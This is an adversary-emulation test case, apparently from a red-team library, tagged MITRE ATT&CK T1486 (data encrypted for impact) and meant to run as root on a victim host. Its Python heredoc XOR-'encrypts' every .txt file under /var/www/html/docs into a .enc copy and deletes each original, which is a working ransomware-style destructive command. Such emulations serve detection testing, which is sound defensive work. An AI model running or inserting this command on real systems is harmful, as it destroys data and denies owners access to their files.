# id: H-T1486-python-encrypt
# attack: T1486
# tactic: impact
# name: "Mã hoá" file web bằng Python (XOR) thay vì openssl
# executor: victim-root
python3 - <<'PY'
import glob, os
for f in glob.glob('/var/www/html/docs/*.txt'):
    data = open(f, 'rb').read()
    open(f + '.enc', 'wb').write(bytes(b ^ 0x5A for b in data)); os.remove(f)
PY
